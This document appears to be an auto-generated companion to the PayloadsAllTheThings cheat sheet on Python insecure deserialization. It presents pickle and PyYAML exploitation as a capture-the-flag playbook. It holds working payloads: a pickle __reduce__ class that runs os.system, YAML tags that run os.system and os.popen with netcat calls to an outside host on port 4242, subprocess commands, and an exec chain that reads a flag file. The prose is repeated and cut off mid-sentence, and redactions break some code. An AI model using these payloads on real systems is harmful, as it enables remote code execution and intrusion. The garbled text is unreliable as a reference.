# Python Deserialization

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8E43F10C8435BE60`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: Insecure Deserialization/Python.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/Insecure%20Deserialization/Python.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Tools Methodology Pickle PyYAML References

## Concept

Tools Methodology Pickle PyYAML References

## Objective

Reproduce the documented solution for Python Deserialization and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Pickle
- Pickle (command 2)
- Pickle (command 3)
- PyYAML

## Tools

netcat, python, file

## Phases

### analysis: Pickle

The following code is a simple example of using cPickle in order to generate an auth_token which is a serialized User object. :warning: import cPickle will only work on Python 2 The vulnerability is introduced when a token is loaded from an user input. Python 2.7 documentation clearly states Pickle should never be used with untrusted sources. Let's create a malicious data that will execute arbitrary code on the server. The pickle module is not secure against erroneous or maliciously constructed

```python
import cPickle
from base64 import b64encode, b64decode

class User:
    def __init__(self):
        self.username = "anonymous"
        self.password = <REDACTED_SECRET>"
        self.rank     = "guest"

h = User()
auth_token = b64encode(cPickle.dumps(h))
print("Your Auth Token : {}").format(auth_token)
```

### analysis: Pickle (command 2)

The following code is a simple example of using cPickle in order to generate an auth_token which is a serialized User object. :warning: import cPickle will only work on Python 2 The vulnerability is introduced when a token is loaded from an user input. Python 2.7 documentation clearly states Pickle should never be used with untrusted sources. Let's create a malicious data that will execute arbitrary code on the server. The pickle module is not secure against erroneous or maliciously constructed

```python
new_token = raw_input("New Auth Token : ")
token = <REDACTED_SECRET>
print "Welcome {}".format(token.username)
```

### analysis: Pickle (command 3)

The following code is a simple example of using cPickle in order to generate an auth_token which is a serialized User object. :warning: import cPickle will only work on Python 2 The vulnerability is introduced when a token is loaded from an user input. Python 2.7 documentation clearly states Pickle should never be used with untrusted sources. Let's create a malicious data that will execute arbitrary code on the server. The pickle module is not secure against erroneous or maliciously constructed

```python
import cPickle, os
from base64 import b64encode, b64decode

class Evil(object):
    def __reduce__(self):
        return (os.system,("whoami",))

e = Evil()
evil_token = b64encode(cPickle.dumps(e))
print("Your Evil Token : {}").format(evil_token)
```

### analysis: PyYAML

YAML deserialization is the process of converting YAML-formatted data back into objects in programming languages like Python, Ruby, or Java. YAML (YAML Ain't Markup Language) is popular for configuration files and data serialization because it is human-readable and supports complex data structures. Since PyYaml version 6.0, the default loader for load has been switched to SafeLoader mitigating the risks against Remote Code Execution. PR #420 - Fix The vulnerable sinks are now yaml.unsafe_load an

Documented artifact:
!!python/object/apply:time.sleep [10]
!!python/object/apply:builtins.range [1, 10, 1]
!!python/object/apply:os.system ["nc {target_ip} 4242"]
!!python/object/apply:os.popen ["nc {target_ip} 4242"]
!!python/object/new:subprocess [["ls","-ail"]]
!!python/object/new:subprocess.check_output [["ls","-ail"]]

### analysis: PyYAML (command 2)

YAML deserialization is the process of converting YAML-formatted data back into objects in programming languages like Python, Ruby, or Java. YAML (YAML Ain't Markup Language) is popular for configuration files and data serialization because it is human-readable and supports complex data structures. Since PyYaml version 6.0, the default loader for load has been switched to SafeLoader mitigating the risks against Remote Code Execution. PR #420 - Fix The vulnerable sinks are now yaml.unsafe_load an

Documented artifact:
!!python/object/apply:subprocess.Popen
- ls

### analysis: PyYAML (command 3)

YAML deserialization is the process of converting YAML-formatted data back into objects in programming languages like Python, Ruby, or Java. YAML (YAML Ain't Markup Language) is popular for configuration files and data serialization because it is human-readable and supports complex data structures. Since PyYaml version 6.0, the default loader for load has been switched to SafeLoader mitigating the risks against Remote Code Execution. PR #420 - Fix The vulnerable sinks are now yaml.unsafe_load an

Documented artifact:
!!python/object/new:str
state: !!python/tuple
- 'print(getattr(open("flag\x2etxt"), "read")())'
- !!python/object/new:Warning
  state:
    update: !!python/name:exec

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `Insecure Deserialization/Python.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/Insecure%20Deserialization/Python.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
